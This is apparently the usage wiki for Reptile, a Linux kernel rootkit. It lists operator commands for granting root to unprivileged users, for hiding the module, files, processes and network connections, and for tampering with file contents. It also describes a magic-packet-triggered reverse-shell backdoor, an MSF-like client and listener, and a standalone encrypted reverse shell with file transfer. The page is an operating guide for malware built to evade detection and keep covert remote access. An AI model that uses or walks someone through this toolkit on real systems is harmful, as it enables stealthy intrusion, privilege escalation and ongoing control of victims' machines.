Welcome to the Reptile wiki! Here you can see the Reptile's feature usage.

## Give root to unprivileged users

To get root privileges just type: `/reptile/reptile_cmd root`

## Hide Module

To hide reptile's kernel module: `/reptile/reptile_cmd hide-module`
<br>To unhide reptile's kernel module: `/reptile/reptile_cmd show-module`

## Hide files and directories

All files and folders that has `reptile` in the name will be hidden. You can configure this in installation script.

To hide files and folders: `/reptile/reptile_cmd hide`
<br>To unhide files and folders: `/reptile/reptile_cmd show`

**Warning: If you unhide files and folders, then you will unhide processes!**

## Hide processes

To hide processes: `/reptile/reptile_cmd hide <pid>`
<br>To unhide processes: `/reptile/reptile_cmd show <pid>`

## Hide TCP/IP connections

Hide: `/reptile/reptile_cmd conn <IP> <port> hide`
<br>Unhide: `/reptile/reptile_cmd conn <IP> <port> show`

## File content tampering

All content between tags will be hidden:
```
#<reptile> 
content to hide 
#</reptile>
```
You can configure these tags in installation script.

## Backdoor

The backdoor is a reverse shell triggered by a magic packet sent via TCP, UDP or ICMP protocol.

## Client

Compiling:
```
./setup client
```
The client is MSF-like and its usage is very easy. Run `./client` and just type `help` to see the commands.

<br>
<p align="center">
   <img src="https://imgur.com/1BW2v8a.png">
</p> 
<br>

There are another two binaries: `listener` and `packet`. The `client` binary will handle `listener` and `packet` but you can use them separately if you want:

<br>
<p align="center">
   <img src="https://imgur.com/MTKBqrm.png" width="580" height="410">
</p>
<br>

## Shell

The shell easy to use, just type `help` to see the commands. 

- It already hide its process and connection. 
- Its connection is encrypted
- There is a file uploader and file downloader inside. 
- You can set a delay to receive a reverse connection every time you want. 
- If you run `shell` you will get a full TTY/PTY shell like ssh.

<br>
<p align="center">
   <img src="https://imgur.com/jw568Ad.png">
</p>
<br>

You can compile this shell in a standalone version to use without the Kernel Module:
```
./setup reverse
```
You will need to use `listener` to connect with the standalone reverse shell, because you won't send magic packets. Just compile with: `./setup client` and use `listener` binary!